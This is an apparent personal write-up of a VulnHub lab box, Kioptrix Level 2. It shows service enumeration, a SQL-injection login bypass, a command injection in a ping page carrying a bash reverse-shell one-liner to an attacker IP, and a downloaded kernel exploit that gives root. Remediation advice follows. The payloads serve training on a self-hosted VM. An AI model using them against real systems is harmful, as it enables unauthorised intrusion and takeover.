# Kioptrix Level 2

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-10 |
| **Techniques** | Enumeration, SQL Injection, Command Injection, Reverse Shell, Privilege Escalation |
| **Tools** | nmap, netcat |

## Summary

*Kioptrix Level 2 is a beginner Linux box (VulnHub) on an old CentOS 4 stack. The chain: enumerate the services (Apache 2.0.52, OpenSSH 3.9, CUPS, MySQL), bypass the web login with a classic SQL injection, abuse an OS command-injection flaw in the post-login "ping" page to land a bash reverse shell as the apache user, then escalate to root by compiling and running a public CentOS 4 kernel exploit ([Exploit-DB 9545](https://www.exploit-db.com/exploits/9545)).*

## Target & scope

- **Platform / source:** VulnHub — Kioptrix Level 2 (local VMware VM)
- **Target:** first 192.168.56.104 (host-only), later **192.168.68.105** after switching to bridged adapter
- **Exposed services:** SSH 22, HTTP 80, rpcbind 111, HTTPS 443, IPP/CUPS 631, MySQL 3306
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

### Port & service scan

```bash
sudo nmap -sS -sV 192.168.56.1/24
```

| Port | Service | Version |
| --- | --- | --- |
| 22/tcp | ssh | OpenSSH 3.9p1 (protocol 1.99) |
| 80/tcp | http | Apache httpd 2.0.52 (CentOS) |
| 111/tcp | rpcbind | 2 (RPC #100000) |
| 443/tcp | ssl/https? | not identified |
| 631/tcp | ipp | CUPS 1.1 |
| 3306/tcp | mysql | MySQL (unauthorized) |

The live target is the **web app on port 80**.

## Findings

1. **SQL injection — authentication bypass.** The login form builds its query from unsanitised input, so `' OR 1=1 -- ` logs in with no valid credentials.
2. **OS command injection — the post-login "ping" page.** After login, a page pings a host you supply by passing your input into a shell command, so appending `; <cmd>` runs arbitrary OS commands as **apache**.
3. **Local privilege escalation — outdated CentOS 4 kernel.** Vulnerable to [Exploit-DB 9545](https://www.exploit-db.com/exploits/9545).
4. **End-of-life stack.** CentOS 4, Apache 2.0.52, OpenSSH 3.9p1 and CUPS 1.1 are all long unsupported.

## Exploitation

### 1. Bypass the login (SQL injection)

```txt
' OR 1=1 --
```

The assembled query becomes `SELECT * FROM users WHERE username='' OR 1=1 -- ' AND password='...'` → always true.

### 2. Command injection → code execution

```bash
127.0.0.1; whoami
# -> apache
```

### 3. Reverse shell (plus a networking gotcha)

```bash
127.0.0.1; bash -c 'bash -i >& /dev/tcp/192.168.68.116/1234 0>&1'
```

**Gotcha — the shell wouldn't connect at first.** The box was on a **host-only** network with no route to my attacker IP. Fix: switch the VM to **bridged** so it joins the same LAN.

### 4. Privilege escalation — kernel exploit

```bash
# on the attacker: serve the exploit
python3 -m http.server 80

# on the target (apache shell):
wget http://192.168.68.116/9545.c
gcc 9545.c -o exploit
./exploit
id
# uid=0(root)
```

## Proof / flags

```bash
id
# uid=0(root) gid=0(root)
```

## Remediation

- **SQL injection — Critical.** Use parameterised queries / prepared statements.
- **OS command injection — Critical.** Never pass user input to a shell.
- **End-of-life kernel / OS — Critical.** Upgrade to a supported, patched OS.
- **Outdated services — High.** Patch/upgrade; disable unneeded services (CUPS, rpcbind).
- **MySQL exposed on 3306 — Medium.** Bind to localhost, require strong credentials.

## Lessons & what I looked up

- **Reliance this box:** Hint used — SQLi bypass, command injection and reverse shell I worked out myself; I looked up the kernel exploit.
- **Biggest learnings:** (1) a reverse shell needs **network reachability**; (2) `' OR 1=1 -- ` still beats a naive login; (3) old boxes usually ship `gcc`, so "download source → compile on target → run" is reliable.

> This box is my first **command-injection** foothold.

---

Related: Concept: SQL Injection (SQLi & SQLMap) · Concept: Shells (Bind, Reverse & Listeners) · Playbook: Network Service Exploitation (Foothold → Privesc)
